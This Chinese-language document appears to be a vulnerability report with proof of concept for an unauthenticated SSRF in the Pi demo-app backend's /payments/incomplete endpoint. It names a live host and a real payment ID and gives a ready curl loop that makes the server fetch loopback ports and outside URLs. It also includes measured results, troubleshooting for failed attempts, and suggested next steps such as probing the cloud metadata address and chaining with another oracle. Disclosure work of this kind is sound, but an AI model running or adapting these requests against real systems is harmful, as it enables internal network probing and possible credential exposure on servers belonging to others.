# Pi demo-app 后端 /payments/incomplete：未鉴权对请求体 _link 的服务端取址（SSRF）

## 0. 一句话

`POST /payments/incomplete` 无会话校验，读取 `req.body.payment.transaction._link` 后由服务端 `axios.get()` 直接抓取该 URL（与公开源码 `pi-apps/demo` `backend/src/handlers/payments.ts` 一致）。用一个真实存在的 paymentId 当引子，只改 `_link`，即可让目标服务器访问任意地址。

## 1. 前置条件

- 目标可达，无需 Cookie / Token / API Key。
- 需要一个真实存在的 paymentId 才能进入取址分支：从 Pi 测试网账本
  `https://api.testnet.minepi.com/accounts/<APP_ACCOUNT>/transactions` 的交易 memo 取，
  例如 `pSGclbAk01GAYsQZXBZRbZFGKz9O`。
- 拿不到真实 id 时请求只会走 `not_found`，**不会触发取址**。

## 2. 基准请求

```http
POST /payments/incomplete HTTP/1.1
Host: backend.demo-app.minepi.com
Content-Type: application/json

{"payment":{"identifier":"pSGclbAk01GAYsQZXBZRbZFGKz9O","transaction":{"txid":"probe","_link":"http://example.com/"}}}
```
→ `HTTP 400 {"error":"mismatch","message":"Payment id doesn't match"}`（进入取址 + memo 比对分支）

## 3. 验证取址确实在服务端

只改 `_link`，其余不变：

```bash
ID=pSGclbAk01GAYsQZXBZRbZFGKz9O
for U in 'http://example.com/' 'http://127.0.0.1:8000/' 'http://127.0.0.1:1/' \
         'https://httpbingo.org/status/500' 'https://httpbingo.org/delay/3'; do
  echo "== $U"
  curl -sS -o /dev/null -w '%{http_code} %{time_total}\n' \
    -X POST https://backend.demo-app.minepi.com/payments/incomplete \
    -H 'Content-Type: application/json' \
    -d "{\"payment\":{\"identifier\":\"$ID\",\"transaction\":{\"txid\":\"probe\",\"_link\":\"$U\"}}}"
done
```

实测结果：

| _link | 响应 | 耗时 | 含义 |
|---|---|---|---|
| `http://example.com/` | 400 mismatch | 9.71s | 基线 |
| `http://127.0.0.1:8000/` | 400 mismatch | 4.37s | 回环该端口有服务，抓取成功 |
| `http://127.0.0.1:1/` | 500 internal_error | — | 回环不可用端口，取址抛异常 |
| `https://httpbingo.org/status/500` | 500 | — | 远端 5xx 被当作异常 |
| `https://httpbingo.org/delay/3` | 400 mismatch | 16.11s | 耗时随远端延迟增长 |

## 4. 判据

- 回环「有服务端口」→ 400 mismatch；「无服务端口」→ 500 internal_error：可做内网/回环端口可达性 oracle；
- 响应耗时随远端 URL 的延迟变化：证明请求由服务端发出，不是前端/回显伪造；
- 全程无 Cookie / Authorization：未认证 SSRF。

## 5. 失败常见原因

- 全是 `not_found`：没有用真实 paymentId，根本没进入取址分支；先解决 id 来源。
- 全部 400 且耗时无差异：出网被策略限速，或 `_link` 有白名单/协议限制；试 http/https 与内网地址各一发做对照。
- 全 500：`_link` 不可达；先用已知可达的公网 URL 建立基线，再用回环可达端口做阳性对照。
- 直连超时：改走代理；代理返回统一错误页时加 `--noproxy '*'` 对照。

## 6. 边界与下一步

- 盲 SSRF：不回显抓取到的响应体，只能用「状态码分支 + 耗时」做 oracle。
- 云元数据地址 `169.254.169.254` 是否可达取决于出网策略，未在本次验证中取证，不要直接写成实锤。
- 结合同库「订单存在性 oracle」条目：先用 `/payments/incomplete` 判别真实 id，再以此 id 驱动取址。